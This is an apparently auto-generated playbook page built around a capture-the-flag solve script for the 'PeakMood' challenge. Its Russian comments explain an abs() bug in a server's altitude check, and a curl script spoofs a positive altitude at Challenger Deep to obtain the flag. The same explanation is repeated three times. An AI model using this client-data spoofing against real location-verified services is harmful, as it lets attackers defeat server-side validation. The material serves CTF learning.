# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-032077B914910EE4`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: peakmood/solve/solve.sh
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/peakmood/solve/solve.sh
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/bin/bash PeakMood — abs() bug в проверке высоты на сервере.  Сервер сравнивает |reported_alt| с |expected_elevation|, а tier выдаёт по reported_alt напрямую. В terrain_anchors.csv нет ни одной точки с elevation >= 9500м (max — Эверест 8849). Зато есть океанские желоба с elevation -10047..-10935м. Если послать в Tonga Trench / Challenger Deep положительную высоту 10800/10935, то |10935| - |-10935| = 0 (delta пройдёт), а 10935 >= 9500 → tier="FLAG".  Подсказка в условии: "когда ты парня нашла" — пара симметричных значений (+/-). Challenger Deep: 11.3733, 142.5917, expected = -10935m

## Concept

!/bin/bash PeakMood — abs() bug в проверке высоты на сервере.  Сервер сравнивает |reported_alt| с |expected_elevation|, а tier выдаёт по reported_alt напрямую. В terrain_anchors.csv нет ни одной точки с elevation >= 9500м (max — Эверест 8849). Зато есть океанские желоба с elevation -10047..-10935м. Если послать в Tonga Trench / Challenger Deep положительную высоту 10800/10935, то |10935| - |-10935| = 0 (delta пройдёт), а 10935 >= 9500 → tier="FLAG".  Подсказка в условии: "когда ты парня нашла" — пара симметричных значений (+/-). Challenger Deep: 11.3733, 142.5917, expected = -10935m

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Node.js

## Tools

curl

## Phases

### analysis: Review the documented script

!/bin/bash PeakMood — abs() bug в проверке высоты на сервере.  Сервер сравнивает |reported_alt| с |expected_elevation|, а tier выдаёт по reported_alt напрямую. В terrain_anchors.csv нет ни одной точки с elevation >= 9500м (max — Эверест 8849). Зато есть океанские желоба с elevation -10047..-10935м. Если послать в Tonga Trench / Challenger Deep положительную высоту 10800/10935, то |10935| - |-10935| = 0 (delta пройдёт), а 10935 >= 9500 → tier="FLAG".  Подсказка в условии: "когда ты парня нашла" — пара симметричных значений (+/-). Challenger Deep: 11.3733, 142.5917, expected = -10935m

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```bash
#!/bin/bash
# PeakMood — abs() bug в проверке высоты на сервере.
#
# Сервер сравнивает |reported_alt| с |expected_elevation|, а tier выдаёт по reported_alt напрямую.
# В terrain_anchors.csv нет ни одной точки с elevation >= 9500м (max — Эверест 8849).
# Зато есть океанские желоба с elevation -10047..-10935м.
# Если послать в Tonga Trench / Challenger Deep положительную высоту 10800/10935,
# то |10935| - |-10935| = 0 (delta пройдёт), а 10935 >= 9500 → tier="FLAG".
#
# Подсказка в условии: "когда ты парня нашла" — пара симметричных значений (+/-).
set -euo pipefail
BASE=https://peakmood-ou1mhzjv.alfactf.ru

TOK=$(curl -sS -X POST "$BASE/api/v1/session/open" \
  -H "Content-Type: application/json" \
  -d '{"device_id":"solver","client_version":"1.0.0","model":"X"}' | jq -r .session_token)

# Challenger Deep: 11.3733, 142.5917, expected = -10935m
NODE=$(curl -sS -X POST "$BASE/api/v1/geo/update" \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOK" \
  -d '{"lat":11.3733,"lon":142.5917,"reported_alt_m":10935,"vertical_accuracy_m":3.0}' \
  | jq -r .scan.node.id)

for _ in 1 2 3 4 5; do
  curl -sS -X POST "$BASE/api/v1/node/hit" \
    -H "Content-Type: application/json" -H "Authorization: Bearer $TOK" \
    -d "{\"node_id\":\"$NODE\"}" > /dev/null
done

curl -sS -X POST "$BASE/api/v1/node/open" \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOK" \
  -d "{\"node_id\":\"$NODE\"}" | jq -r .loot.artifact_signature
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `peakmood/solve/solve.sh`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/peakmood/solve/solve.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
